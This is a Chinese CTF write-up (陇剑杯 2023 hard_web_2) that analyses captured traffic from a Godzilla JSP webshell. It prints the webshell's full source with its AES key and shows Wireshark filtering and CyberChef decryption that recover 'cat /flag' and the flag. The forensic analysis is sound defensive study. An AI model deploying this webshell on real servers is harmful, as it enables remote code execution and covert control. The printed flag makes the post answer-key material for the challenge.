---
title: "[陇剑杯 2023] hard_web_2：哥斯拉 webshell 流量分析，AES 解密还原命令与 flag"
date: 2026-12-09 15:53:00 +0800
categories: [CTF竞赛]
tags: [陇剑杯, 流量分析, 哥斯拉, webshell, AES, CyberChef]
---

从流量里翻出一个 AES 加密的 shell.jsp（哥斯拉马），密钥写在源码里 `748007e861908c03`。过滤 POST 包、导出请求体，CyberChef 走一遍 AES Decrypt 还原出 `cat /flag`，再把响应体解密拿到 `flag{9236b29d-5488-41e6-a04b-53b0d8276542}`。配图 5 张，步骤可照做。
服务器中根目录下的flag值是多少？
![image-20261209153633-9dz1pr9](https://toxic1-sudo.github.io/assets/posts/longjianbei-2023-hard-web-2/image-20261209153633-9dz1pr9.png)
这里他执行`ls`查看文件的信息
![image-20261209154354-vop4eyk](https://toxic1-sudo.github.io/assets/posts/longjianbei-2023-hard-web-2/image-20261209154354-vop4eyk.png)
这里找到key   748007e861908c03
弹出一个窗口，显示的是 `shell.jsp` 的源码：
```
         <pre><%! String xc="748007e861908c03"; class X extends ClassLoader{public X(ClassLoader z){super(z);}public Class Q(byte[] cb){return super.defineClass(cb, 0, cb.length);} }public byte[] x(byte[] s,boolean m){ try{javax.crypto.Cipher c=javax.crypto.Cipher.getInstance("AES");c.init(m?1:2,new javax.crypto.spec.SecretKeySpec(xc.getBytes(),"AES"));return c.doFinal(s); }catch (Exception e){return null; }}%><%try{byte[] data=new byte[Integer.parseInt(request.getHeader("Content-Length"))];java.io.InputStream inputStream= request.getInputStream();int _num=0;while ((_num+=inputStream.read(data,_num,data.length))<data.length);data=x(data, false);if (session.getAttribute("payload")==null){session.setAttribute("payload",new X(this.getClass().getClassLoader()).Q(data));}else{request.setAttribute("parameters", data);Object f=((Class)session.getAttribute("payload")).newInstance();java.io.ByteArrayOutputStream arrOut=new java.io.ByteArrayOutputStream();f.equals(arrOut);f.equals(pageContext);f.toString();response.getOutputStream().write(x(arrOut.toByteArray(), true));} }catch (Exception e){}%>
```
格式化后的可读版本：
```
 <%
     String xc = "748007e861908c03";

     class X extends ClassLoader {
         public X(ClassLoader z) {
             super(z);
         }

         public Class Q(byte[] cb) {
             return super.defineClass(cb, 0, cb.length);
         }
     }

     public byte[] x(byte[] s, boolean m) {
         try {
             javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES");
             c.init(m ? 1 : 2, new javax.crypto.spec.SecretKeySpec(xc.getBytes(), "AES"));
             return c.doFinal(s);
         } catch (Exception e) {
             return null;
         }
     }
 %>

 <%
     try {
         // 读取请求体数据
         byte[] data = new byte[Integer.parseInt(request.getHeader("Content-Length"))];
         java.io.InputStream inputStream = request.getInputStream();
         int _num = 0;
         while ((_num += inputStream.read(data, _num, data.length)) < data.length);

         // AES 解密
         data = x(data, false);

         // 判断是第一次连接还是执行命令
         if (session.getAttribute("payload") == null) {
             // 第一次：加载 payload 类
             session.setAttribute("payload", new X(this.getClass().getClassLoader()).Q(data));
         } else {
             // 后续：执行命令
             request.setAttribute("parameters", data);
             Object f = ((Class) session.getAttribute("payload")).newInstance();
             java.io.ByteArrayOutputStream arrOut = new java.io.ByteArrayOutputStream();
             f.equals(arrOut);
             f.equals(pageContext);
             f.toString();

             // AES 加密返回结果
             response.getOutputStream().write(x(arrOut.toByteArray(), true));
         }
     } catch (Exception e) {
     }
 %>
```
| 部分 | 功能 |
| --- | --- |
| `xc = "748007e861908c03"` | AES 密钥 |
| `class X` | 自定义类加载器，用于加载动态类 |
| `x(byte[] s, boolean m)` | AES 加密/解密函数 |
| 第一次请求 | 接收并加载 payload 类（存储在 session） |
| 后续请求 | 执行命令，返回加密结果 |
## 解密流程
```
 客户端加密命令 (AES) → 服务端解密 → 执行 → 加密结果 → 返回给客户端
```
这就是哥斯拉 `webshell` 的核心工作机制。
我们想得到服务器上的 flag，经典思路是：
1、通过 POST 方法，往服务器上传（或者说，往服务器上写）一个 `webshell`，在本题中，应该就是 `shell.jsp`；
2、通过蚁剑连接
3、读取 flag
那我们就找 POST 方法：
在 `Wireshark` 的过滤器中，输入：`http contains "POST"`
先看最后一个 POST（第 24362 号流量包）：
右键点击该流量包：
追踪流 -span> HTTP Stream
在弹出的窗口中：
在`显示为`下拉列表框中，选择 `原始数据`。
红颜色部分是：请求流量包
蓝颜色部分是：响应流量包
红蓝两部分又各自分成 2 部分：
`头部` 和 `体`
在`显示为`下拉列表框中，选择 `ASCII` 的时候，`头部` 和 `体` 的分界还很明显；当选择 `原始数据` 的时候，只能通过换行来区分了。
下面的字符串就是请求流量包的 `体` 部分：
![image-20261209154719-zb1ha07](https://toxic1-sudo.github.io/assets/posts/longjianbei-2023-hard-web-2/image-20261209154719-zb1ha07.png)
```
 36d6513e77d49f26df4e661179a6da640fe890ca4905efe429d7e1570c1954f5f575acfcdb5b1a5d0d78c27c2467122b3ad6f592720c732e0951f216576641185eee6e15a2b758d5f6c60f2715abd11a
```
使用在线工具 `https://cyberchef.org` 解码：
💥注意 `AES Decrypt` 的解码参数。
![image-20261209155315-88n1p2v](https://toxic1-sudo.github.io/assets/posts/longjianbei-2023-hard-web-2/image-20261209155315-88n1p2v.png)
解密结果：
```
 cmdLine•
 cat /flag
 methodName••execCommand
```
这个流量包（24362）后面的流量包应该包含 `/flag` 的内容。
找，
`24364` 返回码是：200
右键 `24364`，
追踪流 -span> HTTP Stream
在弹出的窗口中，复制响应流量包的 `体`：
```
 b5c1fadbb7e28da08572486d8e6933a84c5144463f178b352c5bda71cff4e8ffe919f0f115a528ebfc4a79b03aea0e31cb22d460ada998c7657d4d0f1be71ffa
```
使用在线工具 `https://cyberchef.org` 解码：
再走一遍上图中的流程，得到 flag：
```
 flag{9236b29d-5488-41e6-a04b-53b0d8276542}
```
![image-20261209155335-brzlzt7](https://toxic1-sudo.github.io/assets/posts/longjianbei-2023-hard-web-2/image-20261209155335-brzlzt7.png)
